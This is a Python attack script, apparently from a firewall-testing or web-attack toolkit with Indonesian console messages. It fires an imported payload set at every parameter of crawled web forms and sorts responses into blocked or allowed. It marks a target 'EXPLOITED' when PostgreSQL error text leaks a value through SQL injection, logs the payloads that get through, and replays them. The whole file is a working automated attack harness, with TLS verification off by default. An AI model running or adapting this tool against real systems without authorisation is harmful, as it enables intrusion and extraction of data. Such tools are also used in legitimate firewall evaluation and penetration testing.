import os
import json
import time
import uuid
import re
import random
import argparse
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

from payloads import BASE_PAYLOADS

VERIFY_TLS = os.getenv("VERIFY_TLS", "false").lower() == "true"
LOG_FILE = os.getenv("LOG_FILE", "/data/attack_results.jsonl")
UNBLOCKED_FILE = os.getenv("UNBLOCKED_FILE", "/data/unblocked_payloads.jsonl")
DISCOVERED_FILE = os.getenv("DISCOVERED_FILE", "/data/discovered_targets.json")
TIMEOUT = int(os.getenv("REQUEST_TIMEOUT", "10"))


def load_targets(force_rescan=False):
    if force_rescan and os.path.exists(DISCOVERED_FILE):
        os.remove(DISCOVERED_FILE)
    if not os.path.exists(DISCOVERED_FILE):
        from recon import crawl
        return crawl()
    with open(DISCOVERED_FILE) as f:
        return json.load(f)


def classify_result(status_code):
    if status_code in (403, 406):
        return "BLOCKED"
    if status_code == 200:
        return "ALLOWED"
    if status_code in (400, 404, 429):
        return "UNKNOWN"
    if status_code in (500, 502, 503):
        return "ERROR"
    return "UNKNOWN"


def send_payload(target, param, payload, category, mutated=False, is_valid_mutation=True):
    url = target["url"]
    method = target["method"]
    attack_id = str(uuid.uuid4())
    headers = {"X-Attack-ID": attack_id}

    data = {p: (payload if p == param else "1") for p in target["params"]}

    start = time.time()
    status_code, resp_text, resp_len, content_type = None, "", 0, ""
    try:
        if method.upper() == "POST":
            resp = requests.post(url, data=data, headers=headers, timeout=TIMEOUT, verify=VERIFY_TLS)
        else:
            resp = requests.get(url, params=data, headers=headers, timeout=TIMEOUT, verify=VERIFY_TLS)
        status_code = resp.status_code
        resp_text = resp.text
        resp_len = len(resp.content)
        content_type = resp.headers.get("Content-Type", "")
    except requests.RequestException as e:
        resp_text = str(e)

    elapsed = round(time.time() - start, 3)
    result = classify_result(status_code) if status_code else "APP_ERROR"

    sqli_match = re.search(r'invalid input syntax for integer: "([^"]+)"', resp_text) if resp_text else None
    sqli_confirmed = bool(sqli_match)
    leaked_value = sqli_match.group(1) if sqli_match else None
    
    if sqli_confirmed:
        result = "EXPLOITED"
    elif result == "ERROR":
        result = "APP_ERROR"

    log_entry = {
        "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S"),
        "attack_id": attack_id,
        "url": url,
        "method": method,
        "param": param,
        "category": category,
        "payload": payload,
        "mutated": mutated,
        "is_valid_mutation": is_valid_mutation,
        "status_code": status_code,
        "result": result,
        "response_time": elapsed,
        "response_length": resp_len,
        "content_type": content_type,
        "sqli_confirmed": sqli_confirmed,
        "leaked_value": leaked_value,
        "source": "agentic" if mutated else "baseline",
    }

    os.makedirs(os.path.dirname(LOG_FILE), exist_ok=True)
    with open(LOG_FILE, "a") as f:
        f.write(json.dumps(log_entry) + "\n")

    if result == "ALLOWED" or sqli_confirmed:
        os.makedirs(os.path.dirname(UNBLOCKED_FILE), exist_ok=True)
        with open(UNBLOCKED_FILE, "a") as f:
            f.write(json.dumps(log_entry) + "\n")

    return log_entry


def run_attack_cycle(rounds=1, randomize=True, rescan=False):
    targets = load_targets(force_rescan=rescan)
    if not targets:
        print("[!] Tidak ada target ditemukan dari hasil scanning.")
        return

    for r in range(rounds):
        target_list = list(targets)
        if randomize:
            random.shuffle(target_list)
        for target in target_list:
            params = list(target["params"])
            if randomize:
                random.shuffle(params)
            for param in params:
                categories = list(BASE_PAYLOADS.keys())
                if randomize:
                    random.shuffle(categories)
                for category in categories:
                    payload_list = list(BASE_PAYLOADS[category])
                    if randomize:
                        random.shuffle(payload_list)
                    for payload in payload_list:
                        entry = send_payload(target, param, payload, category)
                        leak = f" | LEAK: {entry['leaked_value']}" if entry["sqli_confirmed"] else ""
                        print(f"[{entry['result']}] {target['method']} {target['url']} "
                              f"param={param} cat={category} -> {entry['status_code']}{leak}")


def replay_unblocked(clear_after=True):
    if not os.path.exists(UNBLOCKED_FILE):
        print("[!] Tidak ada payload ALLOWED untuk di-replay.")
        return
    with open(UNBLOCKED_FILE) as f:
        lines = f.readlines()
    for line in lines:
        entry = json.loads(line)
        target = {"url": entry["url"], "method": entry["method"], "params": [entry["param"]]}
        send_payload(target, entry["param"], entry["payload"], entry["category"],
                     mutated=entry.get("mutated", False))
    if clear_after:
        open(UNBLOCKED_FILE, "w").close()


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--rounds", type=int, default=1)
    parser.add_argument("--no-random", action="store_true")
    parser.add_argument("--rescan", action="store_true", help="Scan ulang semua halaman/form sebelum menyerang")
    parser.add_argument("--replay", action="store_true")
    args = parser.parse_args()

    if args.replay:
        replay_unblocked()
    else:
        run_attack_cycle(rounds=args.rounds, randomize=not args.no_random, rescan=args.rescan)
